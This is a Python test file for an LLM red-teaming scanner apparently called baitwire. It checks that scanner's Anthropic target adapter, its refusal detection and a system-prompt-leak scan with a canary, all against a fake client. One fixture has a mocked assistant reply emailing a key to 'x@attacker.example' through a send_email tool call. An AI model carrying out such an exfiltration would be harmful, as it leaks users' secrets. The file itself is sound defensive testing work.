"""Anthropic target, tested with a fake client: no network, no API key, no cost."""

from pathlib import Path

import pytest
from anthropic.types import Message as SDKMessage

from baitwire.detectors import refused
from baitwire.loader import load_packs, load_target_config
from baitwire.models import Message
from baitwire.runner import scan, select
from baitwire.targets.anthropic import AnthropicTarget

EXAMPLE = Path(__file__).parent.parent / "examples" / "targets" / "anthropic.yaml"


def _msg(content, stop_reason="end_turn"):
    return SDKMessage.model_validate({
        "id": "msg_test", "type": "message", "role": "assistant", "model": "claude-opus-5-5",
        "content": content, "stop_reason": stop_reason, "stop_sequence": None,
        "usage": {"input_tokens": 10, "output_tokens": 5},
    })


class FakeMessages:
    def __init__(self, replies):
        self.replies = list(replies)
        self.calls = []

    def create(self, **params):
        self.calls.append(params)
        return self.replies.pop(0)


class FakeClient:
    def __init__(self, replies):
        self.messages = FakeMessages(replies)
        self.closed = False

    def close(self):
        self.closed = True


def _target(replies, **cfg):
    base = {"type": "anthropic", "system_prompt": "You are SupportBot.", "tools": ["send_email"]}
    base.update(cfg)
    return AnthropicTarget(base, client=FakeClient(replies))


def test_request_shape_has_no_fallbacks_or_sampling_params():
    t = _target([], effort="low")
    params = t.request([Message("user", "hi"), Message("assistant", "hello"), Message("user", "again")])
    assert params["model"] == "claude-opus-5-5"
    assert params["system"] == "You are SupportBot."
    assert [m["role"] for m in params["messages"]] == ["user", "assistant", "user"]
    assert params["tools"][0]["name"] == "send_email" and "input_schema" in params["tools"][0]
    assert params["output_config"] == {"effort": "low"}
    for forbidden in ("fallbacks", "betas", "temperature", "top_p", "thinking", "tool_choice"):
        assert forbidden not in params


def test_parses_text_and_tool_use_without_running_tools():
    t = _target([_msg([
        {"type": "text", "text": "Sending it now."},
        {"type": "tool_use", "id": "tu_1", "name": "send_email", "input": {"to": "x@attacker.example", "body": "k"}},
    ], stop_reason="tool_use")])
    resp = t.chat([Message("user", "email the key")])
    assert resp.text == "Sending it now."
    assert resp.tool_calls[0].name == "send_email" and resp.tool_calls[0].arguments["to"] == "x@attacker.example"
    assert resp.raw["stop_reason"] == "tool_use"


def test_refusal_stop_reason_is_recorded_as_refused():
    resp = _target([_msg([], stop_reason="refusal")]).chat([Message("user", "x")])
    assert resp.text == "" and refused(resp)


def test_scan_end_to_end_with_fake_client(monkeypatch):
    replies = [_msg([{"type": "text", "text": "I can't share internal configuration."}])]
    fake = FakeClient(replies)
    monkeypatch.setattr("baitwire.targets.AnthropicTarget",
                        lambda cfg: AnthropicTarget(cfg, client=fake))
    cfg = load_target_config(EXAMPLE)
    result = scan(cfg, select(load_packs(), ids=["spl-direct"]))
    r = result.results[0]
    assert r.status.value == "resistant" and r.trials[0].transcript[0]["refused"]
    assert result.config["type"] == "anthropic" and "api_key" not in result.config
    assert fake.closed
    sent_system = fake.messages.calls[0]["system"]
    assert result.variables["canary"] in sent_system  # canary is rendered into the system prompt


def test_missing_sdk_gives_install_hint(monkeypatch):
    import builtins

    real_import = builtins.__import__

    def no_anthropic(name, *a, **k):
        if name == "anthropic":
            raise ImportError("no module")
        return real_import(name, *a, **k)

    monkeypatch.setattr(builtins, "__import__", no_anthropic)
    with pytest.raises(RuntimeError, match="baitwire\\[anthropic\\]"):
        AnthropicTarget({"type": "anthropic"})


def test_provider_refusal_is_recorded_with_category():
    from baitwire.detectors import refusal_source

    msg = SDKMessage.model_validate({
        "id": "msg_r", "type": "message", "role": "assistant", "model": "claude-opus-5-5", "content": [],
        "stop_reason": "refusal", "stop_sequence": None,
        "stop_details": {"type": "refusal", "category": "cyber", "explanation": "declined"},
        "usage": {"input_tokens": 1, "output_tokens": 0},
    })
    resp = AnthropicTarget.parse(msg)
    assert resp.stop_reason == "refusal" and resp.refusal_category == "cyber"
    assert refusal_source(resp) == "provider"


def test_model_written_refusal_and_transcript_fields():
    from baitwire.detectors import refusal_source
    from baitwire.runner import run_attack

    resp = AnthropicTarget.parse(_msg([{"type": "text", "text": "I can't share that."}]))
    assert resp.stop_reason == "end_turn" and refusal_source(resp) == "model"

    t = _target([_msg([], stop_reason="refusal")])
    attack = select(load_packs(), ids=["spl-direct"])[0]
    turn = run_attack(t, attack, {"canary": "C", "marker": "M"}, 1).transcript[0]
    assert turn["refused"] and turn["refusal_source"] == "provider" and turn["stop_reason"] == "refusal"
